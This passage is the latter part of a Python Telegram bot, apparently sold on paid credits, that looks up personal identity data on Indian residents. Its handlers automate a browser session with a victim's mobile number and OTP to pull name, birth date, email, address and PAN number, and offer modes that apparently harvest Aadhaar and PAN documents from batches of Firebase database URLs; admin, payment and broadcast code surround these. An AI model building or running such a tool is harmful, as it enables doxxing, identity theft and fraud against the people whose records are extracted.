                    edit_message(chat_id, status_mid, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n📲 <b>OTP Sent to {num}!</b>\n\n▸ <b>Enter OTP:</b>", reply_markup=get_cancel_keyboard())
                else:
                    try: driver.quit()
                    except Exception: pass
                    clear_session(chat_id)
                    edit_message(chat_id, status_mid, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n❌ <b>Error:</b> {res_msg}")
            except Exception as e:
                clear_session(chat_id)
                edit_message(chat_id, status_mid, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n❌ <b>Execution Error:</b> {e}")

        threading.Thread(target=_async_launch, daemon=True).start()
        return

    if current_step == 'awaiting_otp':
        otp = message_text.strip()
        if not otp.isdigit() or len(otp) < 4:
            send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n❌ Enter a valid OTP:", reply_markup=get_cancel_keyboard())
            return

        driver = d.get('driver')
        num = d.get('mobile')
        start_time = d.get('start_time', time.time())
        status_msg = send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n⏳ <b>Verifying OTP & Extracting Pan Card...</b>")
        status_mid = status_msg.get('result', {}).get('message_id') if status_msg else None

        def _async_verify():
            try:
                success, result = submit_paisabazaar_otp_and_extract(driver, otp)
                duration = round(time.time() - start_time, 1)
                try: driver.quit()
                except Exception: pass

                if success:
                    deduct_credit(chat_id)
                    u = get_user(chat_id)
                    cr_left = "♾️ Unlimited" if (u.get('lifetime') or check_expiry(u)) else f"{int(u.get('credits', 0))}"
                    fn = result.get('firstName', '')
                    ln = result.get('lastName', '')
                    pan = result.get('panCard', '')
                    report_card = (
                        f"<b>{BOT_NAME}</b>\n{DIVIDER}\n"
                        f"<b>[ 📄 PAN PROFILE DETAILS ]</b>\n\n"
                        f"◆ <b>First Name</b> — <code>{fn}</code>\n"
                        f"◆ <b>Last Name</b> — <code>{ln}</code>\n"
                        f"◆ <b>D.O.B</b> — <code>{result.get('dob', 'N/A')}</code>\n"
                        f"◆ <b>Email</b> — <code>{result.get('emailId', 'N/A')}</code>\n"
                        f"◆ <b>Mobile No.</b> — <code>{result.get('mobileNumber')}</code>\n"
                        f"◆ <b>PAN Card</b> — <code>{pan}</code>\n"
                        f"◆ <b>Address</b> — <code>{result.get('addressLine1')}</code>\n"
                        f"{DIVIDER}\n"
                        f"<i>⚡ Extracted in {duration}s (IST) | Balance: {cr_left}</i>"
                    )
                    clear_session(chat_id)
                    edit_message(chat_id, status_mid, report_card)
                    log_activity(chat_id, "pan_extract", "success", duration)
                else:
                    clear_session(chat_id)
                    msg_disp = "no data found for this number" if "Customer profile data not found" in str(result) else str(result)
                    edit_message(chat_id, status_mid, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n❌ <b>{msg_disp}</b>")
                    log_activity(chat_id, "pan_extract", "failed", duration, error=str(result))
            except Exception as e:
                try: driver.quit()
                except Exception: pass
                clear_session(chat_id)
                edit_message(chat_id, status_mid, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n❌ <b>Error:</b> {e}")

        threading.Thread(target=_async_verify, daemon=True).start()
        return

# ============== CALLBACK QUERY HANDLER ==============
def handle_callback_query(cq):
    global MAINTENANCE_MODE
    cq_id = cq['id']
    from_user = cq['from']
    chat_id = from_user['id']
    data = cq.get('data', '')
    msg = cq.get('message', {})
    message_id = msg.get('message_id')

    _telegram_session.post(f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/answerCallbackQuery", json={'callback_query_id': cq_id})

    fb_modes = {
        'fb_to_adhar': ('🔥 FIREBASE TO ADHAR', 'fb_to_adhar'),
        'fb_to_pan_details': ('💳 FIREBASE TO PAN DETAILS', 'fb_to_pan_details'),
        'fb_to_pan_pdfs': ('📄 FIREBASE TO PAN PDFs', 'fb_to_pan_pdfs'),
        'fb_to_adhar_pan_pdfs': ('📦 FIREBASE TO ADHAR & PAN PDFs', 'fb_to_adhar_pan_pdfs'),
    }

    if data in fb_modes:
        if MAINTENANCE_MODE and chat_id not in OWNER_IDS:
            edit_message(chat_id, message_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n🔧 <b>Bot Under Maintenance</b>")
            return
        if not credit_gate(chat_id):
            return
        title, mode_key = fb_modes[data]
        set_session(chat_id, 'awaiting_firebase_batch_urls', {'mode': mode_key})
        edit_message(
            chat_id,
            message_id,
            f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ {title} ]</b>\n\n"
            f"▸ <b>Send Firebase RTDB URL(s)</b> (unlimited batches • max <code>{MAX_BATCH_DEVICES}</code>/batch • <code>{OTP_TIMEOUT}s</code> OTP timeout):",
            reply_markup=get_cancel_keyboard(),
        )
        return

    if data == 'adhar_to_pan_pdf':
        if MAINTENANCE_MODE and chat_id not in OWNER_IDS:
            edit_message(chat_id, message_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n🔧 <b>Bot Under Maintenance</b>")
            return
        if not credit_gate(chat_id):
            return
        set_session(chat_id, 'awaiting_adhar_pdf_input', {'mode': 'adhar_to_pan_pdf'})
        edit_message(
            chat_id,
            message_id,
            f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ 📄 ADHAR TO PAN PDF ]</b>\n\n▸ <b>Enter ACK and 12-digit number to fetch PAN PDF:</b>",
            reply_markup=get_cancel_keyboard()
        )
        return

    if data == 'cancel_action':
        s = get_session(chat_id)
        driver = s.get('data', {}).get('driver')
        if driver:
            try: driver.quit()
            except Exception: pass
        _close_epan_session(s.get('data', {}).get('epan_sess'))
        clear_session(chat_id)
        edit_message(chat_id, message_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<i>✗ Action cancelled.</i>")
        return

    if data == 'check_join':
        if is_channel_member(chat_id):
            show_start_menu(chat_id, from_user.get('first_name', 'User'))
        else:
            edit_message(chat_id, message_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n❌ <b>Not Joined Yet!</b>", reply_markup=get_join_keyboard())
        return

    if data == 'credits':
        show_credits_info(chat_id, message_id)
        return

    if data in ('buy', 'buy_menu'):
        show_buy_menu(chat_id, message_id)
        return

    if data == 'buy_menu_limited':
        track_buy_interest(chat_id)
        kb = {'inline_keyboard': [[{'text': f"◆ {v['name']} — {v['price']}", 'callback_data': f'buy_plan_{k}'}] for k, v in LIMITED_PLANS.items()]}
        kb['inline_keyboard'].append([{'text': '⬅️ Back', 'callback_data': 'buy'}])
        edit_message(chat_id, message_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n🔢 <b>Limited Search Plans</b>", reply_markup=kb)
        return

    if data == 'buy_menu_unlimited':
        track_buy_interest(chat_id)
        kb = {'inline_keyboard': [[{'text': f"◆ {v['name']} — {v['price']}", 'callback_data': f'buy_plan_{k}'}] for k, v in UNLIMITED_PLANS.items()]}
        kb['inline_keyboard'].append([{'text': '⬅️ Back', 'callback_data': 'buy'}])
        edit_message(chat_id, message_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n♾ <b>Unlimited Plans</b>", reply_markup=kb)
        return

    if data.startswith('buy_plan_'):
        plan_id = data.replace('buy_plan_', '')
        plan = LIMITED_PLANS.get(plan_id) or UNLIMITED_PLANS.get(plan_id)
        if not plan: return
        track_buy_interest(chat_id, plan_info=plan)
        back_data = 'buy_menu_limited' if plan_id in LIMITED_PLANS else 'buy_menu_unlimited'
        kb = {'inline_keyboard': [[{'text': '⬅️ Back', 'callback_data': back_data}]]}
        edit_message(
            chat_id,
            message_id,
            f"⚡️ <b>Plan Selected: {plan['name']}</b>\n💰 Amount: <code>{plan['price']}</code>\n\nSend payment proof & User ID to {OWNER_USERNAME}.",
            reply_markup=kb
        )
        return

    if chat_id in OWNER_IDS:
        if data == 'panel_back':
            text, kb = build_admin_panel_text()
            edit_message(chat_id, message_id, text, reply_markup=kb)
            return

        if data == 'panel_toggle_mm':
            MAINTENANCE_MODE = not MAINTENANCE_MODE
            settings_col.update_one({"_id": "config"}, {"$set": {"maintenance_mode": MAINTENANCE_MODE}}, upsert=True)
            text, kb = build_admin_panel_text()
            edit_message(chat_id, message_id, text, reply_markup=kb)
            return

        if data == 'panel_gen_key':
            type_kb = {
                'inline_keyboard': [
                    [{'text': '🔢  Limited (Credits)', 'callback_data': 'key_limited_1'}],
                    [{'text': '♾️  Unlimited (Lifetime)', 'callback_data': 'key_unlimited_1'}],
                    [{'text': '⬅️  Back to Panel', 'callback_data': 'panel_back'}]
                ]
            }
            edit_message(chat_id, message_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ generate key ]</b>", reply_markup=type_kb)
            return

        if data.startswith('key_limited_'):
            amount = int(data.split('_')[-1])
            set_session(chat_id, 'awaiting_key_credits', {'key_amount': amount})
            edit_message(chat_id, message_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\nEnter credits per key:")
            return

        if data.startswith('key_unlimited_'):
            amount = int(data.split('_')[-1])
            set_session(chat_id, 'awaiting_key_days', {'key_amount': amount})
            edit_message(chat_id, message_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\nEnter days validity (0 for Lifetime):")
            return

        if data.startswith('panel_users_'):
            show_users_page(chat_id, int(data.split('_')[-1]), message_id)
            return

        if data == 'panel_revoke':
            set_session(chat_id, 'awaiting_revoke_id', {})
            edit_message(chat_id, message_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\nEnter User ID to revoke:")
            return

        if data == 'panel_search_user':
            set_session(chat_id, 'awaiting_search_user', {})
            edit_message(chat_id, message_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\nEnter User ID or @username:")
            return

        if data == 'panel_broadcast':
            set_session(chat_id, 'awaiting_broadcast_target_choice', {})
            target_kb = {
                'inline_keyboard': [
                    [{'text': '📢 All Users', 'callback_data': 'broadcast_select_all'}],
                    [{'text': '👤 Single User', 'callback_data': 'broadcast_select_single'}],
                    [{'text': '⬅️  Back to Panel', 'callback_data': 'panel_back'}]
                ]
            }
            edit_message(chat_id, message_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ 📣 Send Broadcast To ]</b>", reply_markup=target_kb)
            return

        if data == 'broadcast_select_all':
            set_session(chat_id, 'awaiting_broadcast_msg_all', {})
            edit_message(chat_id, message_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\nSend broadcast text or photo:")
            return

        if data == 'broadcast_select_single':
            set_session(chat_id, 'awaiting_broadcast_user_id', {})
            edit_message(chat_id, message_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\nEnter target User ID or @username:")
            return

        if data == 'confirm_broadcast_all':
            s = get_session(chat_id)
            d = s.get('data', {})
            clear_session(chat_id)
            status_res = send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n⏳ <b>Starting Broadcast...</b>")
            status_msg_id = status_res.get('result', {}).get('message_id') if status_res and status_res.get('ok') else None
            threading.Thread(
                target=run_background_broadcast,
                args=(chat_id, status_msg_id, d.get('broadcast_msg_id'), d.get('text_content'), d.get('photo_file_id')),
                daemon=True
            ).start()
            return

        if data == 'confirm_broadcast_single':
            s = get_session(chat_id)
            d = s.get('data', {})
            target_uid = d.get('target_uid')
            if target_uid:
                if d.get('broadcast_msg_id'):
                    copy_message(int(target_uid), chat_id, d.get('broadcast_msg_id'))
                elif d.get('photo_file_id'):
                    send_photo(int(target_uid), d.get('photo_file_id'), caption=d.get('text_content') or "")
                else:
                    send_message(int(target_uid), d.get('text_content') or "<b>🔊 Message from Admin</b>")
                send_message(chat_id, f"✅ Sent to <code>{target_uid}</code>.")
            clear_session(chat_id)
            return

        if data.startswith('edit_user_'):
            parts = data.split('_')
            if len(parts) == 3:
                uid = parts[2]
                user_doc = users_col.find_one({"_id": uid})
                if not user_doc: return
                ban_btn_text = "🟢 Unban User" if user_doc.get('banned', False) else "🚫 Ban User"
                kb = {
                    'inline_keyboard': [
                        [{'text': '➕ Add/Remove Searches', 'callback_data': f'edit_user_credits_{uid}'}],
                        [{'text': '♾️ Set Unlimited', 'callback_data': f'edit_user_unlimited_{uid}'}],
                        [{'text': '🗑️ Remove Credits', 'callback_data': f'edit_user_confirmreset_{uid}'}],
                        [{'text': ban_btn_text, 'callback_data': f'edit_user_confirmban_{uid}'}],
                        [{'text': '❌ Cancel', 'callback_data': f'edit_user_cancel_{uid}'}]
                    ]
                }
                edit_message(chat_id, message_id, f"<b>✏️ Edit User: {uid}</b>", reply_markup=kb)
            elif len(parts) == 4:
                action, uid = parts[2], parts[3]
                if action == 'cancel':
                    show_user_profile_admin(chat_id, uid, message_id)
                elif action == 'confirmreset':
                    users_col.update_one({"_id": uid}, {"$set": {"credits": 0, "lifetime": False, "is_premium": False}, "$unset": {"expiry": ""}})
                    invalidate_cached_user(uid)
                    show_user_profile_admin(chat_id, uid, message_id)
                elif action == 'confirmban':
                    user_doc = users_col.find_one({"_id": uid})
                    if user_doc:
                        users_col.update_one({"_id": uid}, {"$set": {"banned": not user_doc.get('banned', False)}})
                        invalidate_cached_user(uid)
                    show_user_profile_admin(chat_id, uid, message_id)
                elif action == 'credits':
                    set_session(chat_id, 'awaiting_edit_user_credits', {'target_uid': uid, 'msg_id': message_id})
                    edit_message(chat_id, message_id, f"<b>✏️ Add/Remove Searches ({uid})</b>\nEnter +N or -N:")
                elif action == 'unlimited':
                    set_session(chat_id, 'awaiting_edit_user_unlimited', {'target_uid': uid, 'msg_id': message_id})
                    edit_message(chat_id, message_id, f"<b>✏️ Set Unlimited ({uid})</b>\nEnter 0 for Lifetime, days, or -0 to remove:")

# ============== TELEGRAM POLLING ENGINE ==============
def bot_polling_loop():
    logger.info(f"Bot Polling Loop Started... ({INDIA_LOCATION})")
    offset = 0
    while True:
        try:
            resp = _telegram_session.get(
                f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/getUpdates",
                params={'offset': offset, 'timeout': 20},
                timeout=25
            ).json()
            if resp.get('ok'):
                for update in resp.get('result', []):
                    offset = update['update_id'] + 1
                    if 'message' in update:
                        m = update['message']
                        threading.Thread(target=handle_message, args=(m['chat']['id'], m), daemon=True).start()
                    elif 'callback_query' in update:
                        cq = update['callback_query']
                        threading.Thread(target=handle_callback_query, args=(cq,), daemon=True).start()
        except Exception as e:
            logger.error(f"Polling error: {e}")
            time.sleep(3)

if __name__ == "__main__":
    try:
        bot_polling_loop()
    except KeyboardInterrupt:
        logger.info("KeyboardInterrupt received. Shutting down bot gracefully...")
        sys.exit(0)
